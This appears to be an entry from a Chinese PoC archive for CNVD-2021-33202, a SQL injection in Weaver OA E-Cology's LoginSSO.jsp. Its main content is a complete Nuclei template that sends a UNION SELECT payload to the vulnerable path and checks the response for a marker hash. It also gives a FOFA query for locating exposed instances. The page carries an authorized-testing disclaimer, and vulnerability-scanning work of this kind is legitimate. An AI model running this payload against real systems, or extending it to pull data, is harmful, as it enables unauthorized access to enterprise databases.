---
title: 'CNVD-2021-33202: OA E-Cology LoginSSO.jsp - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: OA E-Cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-33202.yaml
biupoc_url: https://poc.biu.life/ti/eqprCk_RhtX_ExVXAJA8TaAwlkUOpOfPni7ijxwwWRPcR5FgWYR1dyS5S0zcSihT_7687-cuZjbtHL-42XXFnTZOiRDeUNZ3RGmxuhgAuQ
references:
- https://pentest-tools.com/vulnerabilities-exploits/oa-e-cology-loginssojsp-sql-injection-cnvd-2021-33202_1454
- https://s4e.io/tools/e-cology-sql-injection-cnvd-2021-33202
- https://github.com/projectdiscovery/nuclei-templates/issues/5212
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-33202
- https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20LoginSSO.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%20CNVD-2021-33202.md
- https://www.cnblogs.com/0day-li/p/14637680.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B3%9B%E5%BE%AEE-cology-LoginSSO.jsp%E5%AD%98%E5%9C%A8QL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(CNVD-2021-33202).md
- https://github.com/emadshanab/goby-poc/blob/main/weaver-e-cology-oa-system-front-page-sql-injection.json
---

# CNVD-2021-33202: OA E-Cology LoginSSO.jsp - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eqprCk_RhtX_ExVXAJA8TaAwlkUOpOfPni7ijxwwWRPcR5FgWYR1dyS5S0zcSihT_7687-cuZjbtHL-42XXFnTZOiRDeUNZ3RGmxuhgAuQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OA E-Cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

e-cology is an OA office system specially produced for large and medium-sized enterprises. It supports simultaneous office work on PC, mobile and WeChat terminals. There is a SQL injection vulnerability in Panwei e-cology. An attacker could exploit this vulnerability to obtain sensitive information.

## PoC

```yaml
id: CNVD-2021-33202

info:
  name: OA E-Cology LoginSSO.jsp - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    e-cology is an OA office system specially produced for large and medium-sized enterprises. It supports simultaneous office work on PC, mobile and WeChat terminals. There is a SQL injection vulnerability in Panwei e-cology. An attacker could exploit this vulnerability to obtain sensitive information.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20LoginSSO.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%20CNVD-2021-33202.md
    - https://www.cnblogs.com/0day-li/p/14637680.html
  classification:
    cpe: cpe:2.3:a:weaver:e-cology:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="泛微-协同办公OA"
    product: e-cology
    vendor: weaver
  tags: cnvd2021,cnvd,e-cology,sqli,vuln

variables:
  num: "999999999"

http:
  - raw:
      - |
        GET /upgrade/detail.jsp/login/LoginSSO.jsp?id=1%20UNION%20SELECT%20md5({{num}})%20as%20id%20from%20HrmResourceManager HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{md5(num)}}'

      - type: status
        status:
          - 200
# digest: 490a0046304402204a6d45697b9fa7ff12d41140e9f98eb1801f08e646f6d211b004fc5bcd65679702203c5ffcfc7cfc45ce35dadaaf2284075cc4747795f4952b8c37ade6770b1b2e48:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-33202-oa-e-cology-loginsso-jsp-sql-injection.yaml`](../../pocs/2025/2025_cnvd-2021-33202-oa-e-cology-loginsso-jsp-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-33202.yaml
- https://pentest-tools.com/vulnerabilities-exploits/oa-e-cology-loginssojsp-sql-injection-cnvd-2021-33202_1454
- https://s4e.io/tools/e-cology-sql-injection-cnvd-2021-33202
- https://github.com/projectdiscovery/nuclei-templates/issues/5212
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-33202
- https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20LoginSSO.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%20CNVD-2021-33202.md
- https://www.cnblogs.com/0day-li/p/14637680.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B3%9B%E5%BE%AEE-cology-LoginSSO.jsp%E5%AD%98%E5%9C%A8QL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(CNVD-2021-33202).md
- https://github.com/emadshanab/goby-poc/blob/main/weaver-e-cology-oa-system-front-page-sql-injection.json
